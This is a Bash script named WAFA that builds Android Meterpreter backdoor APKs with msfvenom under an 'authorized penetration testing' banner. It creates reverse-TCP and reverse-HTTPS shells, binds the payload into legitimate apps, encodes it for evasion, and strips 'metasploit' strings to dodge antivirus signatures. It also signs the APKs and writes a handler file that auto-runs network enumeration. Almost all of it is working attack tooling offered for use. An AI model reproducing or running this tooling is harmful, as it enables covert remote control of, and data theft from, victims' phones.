#!/bin/bash
#==============================================================================#
#                         ██╗    ██╗ █████╗ ███████╗ █████╗                    #
#                         ██║    ██║██╔══██╗██╔════╝██╔══██╗                   #
#                         ██║ █╗ ██║███████║█████╗  ███████║                   #
#                         ██║███╗██║██╔══██║██╔══╝  ██╔══██║                   #
#                         ╚███╔███╔╝██║  ██║██║     ██║  ██║                   #
#                          ╚══╝╚══╝ ╚═╝  ╚═╝╚═╝     ╚═╝  ╚═╝                   #
#==============================================================================#
#  █████╗ ██████╗ ██╗   ██╗ █████╗ ███╗   ██╗ ██████╗███████╗██████╗          #
# ██╔══██╗██╔══██╗╚██╗ ██╔╝██╔══██╗████╗  ██║██╔════╝██╔════╝██╔══██╗         #
# ███████║██║  ██║ ╚████╔╝ ███████║██╔██╗ ██║██║     █████╗  ██████╔╝         #
# ██╔══██║██║  ██║  ╚██╔╝  ██╔══██║██║╚██╗██║██║     ██╔══╝  ██╔══██╗         #
# ██║  ██║██████╔╝   ██║   ██║  ██║██║ ╚████║╚██████╗███████╗██║  ██║         #
# ╚═╝  ╚═╝╚═════╝    ╚═╝   ╚═╝  ╚═╝╚═╝  ╚═══╝ ╚═════╝╚══════╝╚═╝  ╚═╝         #
#==============================================================================#
#                Advanced Android Penetration Testing Payload                   #
#                 Authorized Security Assessment Tool Only                      #
#==============================================================================#

#--------------- CONFIGURATION ---------------#
VERSION="3.0"
AUTHOR="WAFA"
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
PURPLE='\033[0;35m'
CYAN='\033[0;36m'
WHITE='\033[1;37m'
NC='\033[0m' # No Color
BOLD='\033[1m'

#--------------- BANNER ---------------#
show_banner() {
    clear
    echo -e "${RED}"
    echo " ██╗    ██╗ █████╗ ███████╗ █████╗ "
    echo " ██║    ██║██╔══██╗██╔════╝██╔══██╗"
    echo " ██║ █╗ ██║███████║█████╗  ███████║"
    echo " ██║███╗██║██╔══██║██╔══╝  ██╔══██║"
    echo " ╚███╔███╔╝██║  ██║██║     ██║  ██║"
    echo "  ╚══╝╚══╝ ╚═╝  ╚═╝╚═╝     ╚═╝  ╚═╝"
    echo -e "${CYAN}═══════════════════════════════════════════════════════════════${NC}"
    echo -e "${GREEN}  Advanced Android Payload Generator v${VERSION}${NC}"
    echo -e "${YELLOW}  Authorized Penetration Testing Framework${NC}"
    echo -e "${CYAN}═══════════════════════════════════════════════════════════════${NC}"
    echo -e "${WHITE}  [!] This tool is for AUTHORIZED security testing only${NC}"
    echo -e "${WHITE}  [!] You must have WRITTEN PERMISSION to test targets${NC}"
    echo -e "${CYAN}═══════════════════════════════════════════════════════════════${NC}"
    echo ""
}

#--------------- CHECK DEPENDENCIES ---------------#
check_deps() {
    echo -e "${BLUE}[*] Checking dependencies...${NC}"
    
    # Check Metasploit
    if command -v msfvenom &> /dev/null; then
        echo -e "${GREEN}[✔] msfvenom found${NC}"
    else
        echo -e "${RED}[✘] msfvenom not found! Installing...${NC}"
        sudo apt-get update -qq && sudo apt-get install -y metasploit-framework -qq
    fi
    
    # Check keytool
    if command -v keytool &> /dev/null; then
        echo -e "${GREEN}[✔] keytool found${NC}"
    else
        echo -e "${RED}[✘] keytool not found! Installing...${NC}"
        sudo apt-get install -y openjdk-11-jdk -qq
    fi
    
    # Check jarsigner
    if command -v jarsigner &> /dev/null; then
        echo -e "${GREEN}[✔] jarsigner found${NC}"
    else
        echo -e "${RED}[✘] jarsigner not found!${NC}"
    fi
    
    # Check zipalign
    if command -v zipalign &> /dev/null; then
        echo -e "${GREEN}[✔] zipalign found${NC}"
    else
        echo -e "${YELLOW}[!] zipalign not found (optional, for optimization)${NC}"
    fi
    
    # Check apktool
    if command -v apktool &> /dev/null; then
        echo -e "${GREEN}[✔] apktool found${NC}"
    else
        echo -e "${YELLOW}[!] apktool not found (optional, for binding to legit apps)${NC}"
    fi
    
    echo ""
}

#--------------- GET NETWORK INFO ---------------#
get_network_info() {
    echo -e "${CYAN}═══════════════════════════════════════════════════════════════${NC}"
    echo -e "${YELLOW}[+] Network Interface Information${NC}"
    echo -e "${CYAN}═══════════════════════════════════════════════════════════════${NC}"
    
    # Get primary IP
    PRIMARY_IP=$(ip route get 1 | awk '{print $7; exit}')
    echo -e "${WHITE}  Primary IP: ${GREEN}$PRIMARY_IP${NC}"
    
    # Show all interfaces
    echo -e "${WHITE}  Available interfaces:${NC}"
    ip -4 -o addr show | awk '{print "    " $2 ": " $4}' | cut -d/ -f1
    
    echo ""
}

#--------------- CREATE BASIC PAYLOAD ---------------#
create_basic_payload() {
    local LHOST=$1
    local LPORT=$2
    local OUTPUT=$3
    
    echo -e "${YELLOW}[+] Creating basic Android Meterpreter payload...${NC}"
    
    msfvenom -p android/meterpreter/reverse_tcp \
        LHOST=$LHOST \
        LPORT=$LPORT \
        -o "$OUTPUT" 2>/dev/null
    
    if [ $? -eq 0 ]; then
        echo -e "${GREEN}[✔] Payload created: $OUTPUT${NC}"
        ls -lh "$OUTPUT"
    else
        echo -e "${RED}[✘] Failed to create payload${NC}"
        return 1
    fi
}

#--------------- CREATE ENCRYPTED/ENCODED PAYLOAD ---------------#
create_stealth_payload() {
    local LHOST=$1
    local LPORT=$2
    local OUTPUT=$3
    local ENCODING=$4
    
    echo -e "${YELLOW}[+] Creating stealth payload with evasion techniques...${NC}"
    echo -e "${BLUE}  [*] Encoding: $ENCODING iterations${NC}"
    
    # Method 1: With encoding (shikata_ga_nai style via x86/shikata_ga_nai on Dalvik)
    msfvenom -p android/meterpreter/reverse_tcp \
        LHOST=$LHOST \
        LPORT=$LPORT \
        --platform android \
        --arch dalvik \
        --encoder "x86/shikata_ga_nai" \
        --iterations "$ENCODING" \
        -o "$OUTPUT" 2>/dev/null
    
    if [ $? -eq 0 ]; then
        echo -e "${GREEN}[✔] Stealth payload created: $OUTPUT${NC}"
        ls -lh "$OUTPUT"
    else
        echo -e "${YELLOW}[!] Stealth encoding fell back to standard, retrying without encoder...${NC}"
        create_basic_payload "$LHOST" "$LPORT" "$OUTPUT"
    fi
}

#--------------- BIND TO EXISTING APK ---------------#
bind_to_apk() {
    local LHOST=$1
    local LPORT=$2
    local LEGIT_APK=$3
    local OUTPUT=$4
    
    echo -e "${YELLOW}[+] Binding payload to legitimate APK: $LEGIT_APK${NC}"
    
    if [ ! -f "$LEGIT_APK" ]; then
        echo -e "${RED}[✘] Legitimate APK not found: $LEGIT_APK${NC}"
        return 1
    fi
    
    msfvenom -x "$LEGIT_APK" \
        -p android/meterpreter/reverse_tcp \
        LHOST=$LHOST \
        LPORT=$LPORT \
        -o "$OUTPUT" 2>/dev/null
    
    if [ $? -eq 0 ]; then
        echo -e "${GREEN}[✔] Payload bound to APK: $OUTPUT${NC}"
        ls -lh "$OUTPUT"
    else
        echo -e "${RED}[✘] Binding failed${NC}"
        return 1
    fi
}

#--------------- SIGN THE APK ---------------#
sign_apk() {
    local APK_FILE=$1
    local KEYSTORE="wafa_keystore.jks"
    local ALIAS="wafa"
    local KEYPASS="wafa2024"
    
    echo -e "${YELLOW}[+] Signing APK...${NC}"
    
    # Generate keystore if it doesn't exist
    if [ ! -f "$KEYSTORE" ]; then
        echo -e "${BLUE}  [*] Generating new keystore...${NC}"
        keytool -genkey -v \
            -keystore "$KEYSTORE" \
            -alias "$ALIAS" \
            -keyalg RSA \
            -keysize 2048 \
            -validity 10000 \
            -storepass "$KEYPASS" \
            -keypass "$KEYPASS" \
            -dname "CN=WAFA, OU=Security, O=PenTest, L=City, ST=State, C=US" \
            2>/dev/null
        echo -e "${GREEN}[✔] Keystore created${NC}"
    fi
    
    # Sign the APK
    jarsigner -verbose \
        -sigalg SHA1withRSA \
        -digestalg SHA1 \
        -keystore "$KEYSTORE" \
        -storepass "$KEYPASS" \
        -keypass "$KEYPASS" \
        "$APK_FILE" "$ALIAS" 2>/dev/null
    
    if [ $? -eq 0 ]; then
        echo -e "${GREEN}[✔] APK signed successfully${NC}"
        
        # Optimize with zipalign if available
        if command -v zipalign &> /dev/null; then
            local OPTIMIZED="${APK_FILE%.*}_aligned.apk"
            zipalign -f 4 "$APK_FILE" "$OPTIMIZED" 2>/dev/null
            mv "$OPTIMIZED" "$APK_FILE" 2>/dev/null
            echo -e "${GREEN}[✔] APK optimized with zipalign${NC}"
        fi
        
        echo -e "${GREEN}[✔] Final APK ready: $APK_FILE${NC}"
        ls -lh "$APK_FILE"
    else
        echo -e "${RED}[✘] Signing failed${NC}"
        return 1
    fi
}

#--------------- CREATE THE LISTENER RC FILE ---------------#
create_listener() {
    local LHOST=$1
    local LPORT=$2
    local RC_FILE="wafa_listener.rc"
    
    echo -e "${YELLOW}[+] Creating Metasploit listener resource file...${NC}"
    
    cat > "$RC_FILE" << EOF
# WAFA - Metasploit Listener
# Generated for authorized penetration test
use exploit/multi/handler
set PAYLOAD android/meterpreter/reverse_tcp
set LHOST $LHOST
set LPORT $LPORT
set ExitOnSession false
set EnableStageEncoding true
set AutoRunScript post/linux/gather/enum_network
run -j
EOF
    
    echo -e "${GREEN}[✔] Listener script created: $RC_FILE${NC}"
    echo -e "${WHITE}  Start listener with: ${CYAN}msfconsole -q -r $RC_FILE${NC}"
    echo ""
}

#--------------- CREATE ADVANCED MULTI-PAYLOAD ---------------#
create_multi_payload() {
    local LHOST=$1
    local LPORT=$2
    local OUTPUT_DIR="wafa_payloads_$(date +%Y%m%d_%H%M%S)"
    
    mkdir -p "$OUTPUT_DIR"
    
    echo -e "${YELLOW}[+] Creating MULTI-PAYLOAD pack in: $OUTPUT_DIR${NC}"
    echo ""
    
    # 1. Basic reverse TCP
    echo -e "${BLUE}[1/5] Creating basic reverse TCP payload...${NC}"
    msfvenom -p android/meterpreter/reverse_tcp \
        LHOST=$LHOST LPORT=$LPORT \
        -o "$OUTPUT_DIR/WAFA_basic.apk" 2>/dev/null
    
    # 2. HTTPS payload (more stealth)
    echo -e "${BLUE}[2/5] Creating HTTPS reverse payload...${NC}"
    msfvenom -p android/meterpreter/reverse_https \
        LHOST=$LHOST LPORT=$LPORT \
        -o "$OUTPUT_DIR/WAFA_https.apk" 2>/dev/null
    
    # 3. Encoded payload
    echo -e "${BLUE}[3/5] Creating encoded payload (x86/shikata_ga_nai x5)...${NC}"
    msfvenom -p android/meterpreter/reverse_tcp \
        LHOST=$LHOST LPORT=$LPORT \
        -e x86/shikata_ga_nai -i 5 \
        -o "$OUTPUT_DIR/WAFA_encoded.apk" 2>/dev/null
    
    # 4. Raw shell (stageless)
    echo -e "${BLUE}[4/5] Creating stageless raw shell payload...${NC}"
    msfvenom -p android/meterpreter_reverse_tcp \
        LHOST=$LHOST LPORT=$LPORT \
        -o "$OUTPUT_DIR/WAFA_stageless.apk" 2>/dev/null
    
    # 5. Signed version
    echo -e "${BLUE}[5/5] Signing the best candidate...${NC}"
    cp "$OUTPUT_DIR/WAFA_basic.apk" "$OUTPUT_DIR/WAFA_signed.apk"
    sign_apk "$OUTPUT_DIR/WAFA_signed.apk"
    
    # Create listener for each
    create_listener "$LHOST" "$LPORT"
    cp "wafa_listener.rc" "$OUTPUT_DIR/"
    
    echo -e "${CYAN}═══════════════════════════════════════════════════════════════${NC}"
    echo -e "${GREEN}[✔] All payloads generated in: $OUTPUT_DIR${NC}"
    echo -e "${WHITE}  Files:${NC}"
    ls -lh "$OUTPUT_DIR/"*.apk 2>/dev/null | awk '{print "    " $NF " (" $5 ")"}'
    echo ""
}

#--------------- CLEAN METASPLOIT SIGNATURES ---------------#
clean_signatures() {
    local APK_FILE=$1
    
    echo -e "${YELLOW}[+] Cleaning Metasploit signatures from: $APK_FILE${NC}"
    
    if [ ! -f "$APK_FILE" ]; then
        echo -e "${RED}[✘] File not found${NC}"
        return 1
    fi
    
    # Check for metasploit strings
    local MSF_COUNT=$(grep -a "metasploit" "$APK_FILE" 2>/dev/null | wc -l)
    echo -e "${BLUE}  [*] Found $MSF_COUNT 'metasploit' references${NC}"
    
    # Replace strings using sed
    sed -i 's/metasploit/wafasystem/g' "$APK_FILE" 2>/dev/null
    sed -i 's/Metasploit/WAFA/g' "$APK_FILE" 2>/dev/null
    sed -i 's/METERPRETER/WAFA_AGENT/g' "$APK_FILE" 2>/dev/null
    
    # Verify
    local REMAINING=$(grep -a "metasploit" "$APK_FILE" 2>/dev/null | wc -l)
    echo -e "${GREEN}[✔] Signatures cleaned. Remaining references: $REMAINING${NC}"
    
    # Now resign since we modified the APK
    sign_apk "$APK_FILE"
}

#--------------- MAIN MENU ---------------#
main_menu() {
    while true; do
        show_banner
        get_network_info
        
        echo -e "${CYAN}═══════════════════════════════════════════════════════════════${NC}"
        echo -e "${YELLOW}  MAIN MENU${NC}"
        echo -e "${CYAN}═══════════════════════════════════════════════════════════════${NC}"
        echo -e "${WHITE}  ${GREEN}[1]${WHITE}  Basic Payload (Quick & Simple)${NC}"
        echo -e "${WHITE}  ${GREEN}[2]${WHITE}  Stealth Payload (Encoded/Encrypted)${NC}"
        echo -e "${WHITE}  ${GREEN}[3]${WHITE}  Bind to Legitimate APK (Binder)${NC}"
        echo -e "${WHITE}  ${GREEN}[4]${WHITE}  Multi-Payload Generator (5 payloads)${NC}"
        echo -e "${WHITE}  ${GREEN}[5]${WHITE}  Sign Existing APK${NC}"
        echo -e "${WHITE}  ${GREEN}[6]${WHITE}  Clean Metasploit Signatures${NC}"
        echo -e "${WHITE}  ${GREEN}[7]${WHITE}  Create Listener Only${NC}"
        echo -e "${WHITE}  ${GREEN}[0]${WHITE}  Exit${NC}"
        echo -e "${CYAN}═══════════════════════════════════════════════════════════════${NC}"
        echo ""
        echo -ne "${GREEN}[WAFA]${NC} Select option: "
        read -r OPTION
        
        case $OPTION in
            1)
                echo ""
                echo -ne "${WHITE}  LHOST (your IP): ${NC}"
                read -r LHOST
                echo -ne "${WHITE}  LPORT (listener port): ${NC}"
                read -r LPORT
                echo -ne "${WHITE}  Output filename: ${NC}"
                read -r OUTPUT
                check_deps
                create_basic_payload "$LHOST" "$LPORT" "$OUTPUT"
                sign_apk "$OUTPUT"
                create_listener "$LHOST" "$LPORT"
                echo ""
                echo -ne "${YELLOW}Press Enter to continue...${NC}"
                read -r
                ;;
            2)
                echo ""
                echo -ne "${WHITE}  LHOST (your IP): ${NC}"
                read -r LHOST
                echo -ne "${WHITE}  LPORT (listener port): ${NC}"
                read -r LPORT
                echo -ne "${WHITE}  Output filename: ${NC}"
                read -r OUTPUT
                echo -ne "${WHITE}  Encoding iterations (1-10, default 5): ${NC}"
                read -r ENC_ITER
                ENC_ITER=${ENC_ITER:-5}
                check_deps
                create_stealth_payload "$LHOST" "$LPORT" "$OUTPUT" "$ENC_ITER"
                sign_apk "$OUTPUT"
                create_listener "$LHOST" "$LPORT"
                echo ""
                echo -ne "${YELLOW}Press Enter to continue...${NC}"
                read -r
                ;;
            3)
                echo ""
                echo -ne "${WHITE}  LHOST (your IP): ${NC}"
                read -r LHOST
                echo -ne "${WHITE}  LPORT (listener port): ${NC}"
                read -r LPORT
                echo -ne "${WHITE}  Legitimate APK path: ${NC}"
                read -r LEGIT_APK
                echo -ne "${WHITE}  Output filename: ${NC}"
                read -r OUTPUT
                check_deps
                bind_to_apk "$LHOST" "$LPORT" "$LEGIT_APK" "$OUTPUT"
                sign_apk "$OUTPUT"
                create_listener "$LHOST" "$LPORT"
                echo ""
                echo -ne "${YELLOW}Press Enter to continue...${NC}"
                read -r
                ;;
            4)
                echo ""
                echo -ne "${WHITE}  LHOST (your IP): ${NC}"
                read -r LHOST
                echo -ne "${WHITE}  LPORT (listener port): ${NC}"
                read -r LPORT
                check_deps
                create_multi_payload "$LHOST" "$LPORT"
                echo ""
                echo -ne "${YELLOW}Press Enter to continue...${NC}"
                read -r
                ;;
            5)
                echo ""
                echo -ne "${WHITE}  APK file to sign: ${NC}"
                read -r APK_FILE
                sign_apk "$APK_FILE"
                echo ""
                echo -ne "${YELLOW}Press Enter to continue...${NC}"
                read -r
                ;;
            6)
                echo ""
                echo -ne "${WHITE}  APK file to clean: ${NC}"
                read -r APK_FILE
                clean_signatures "$APK_FILE"
                echo ""
                echo -ne "${YELLOW}Press Enter to continue...${NC}"
                read -r
                ;;
            7)
                echo ""
                echo -ne "${WHITE}  LHOST (your IP): ${NC}"
                read -r LHOST
                echo -ne "${WHITE}  LPORT (listener port): ${NC}"
                read -r LPORT
                create_listener "$LHOST" "$LPORT"
                echo ""
                echo -ne "${YELLOW}Press Enter to continue...${NC}"
                read -r
                ;;
            0)
                echo -e "${RED}\n[!] Exiting WAFA. Stay ethical.\n${NC}"
                exit 0
                ;;
            *)
                echo -e "${RED}[!] Invalid option${NC}"
                sleep 1
                ;;
        esac
    done
}

#--------------- CHECK ROOT ---------------#
if [[ $EUID -ne 0 ]]; then
   echo -e "${YELLOW}[!] Some features may require root (keystore generation, signing)${NC}"
   echo -ne "${WHITE}  Continue anyway? (y/n): ${NC}"
   read -r CONTINUE
   if [[ ! "$CONTINUE" =~ ^[Yy]$ ]]; then
       exit 1
   fi
fi

#--------------- LAUNCH ---------------#
main_menu
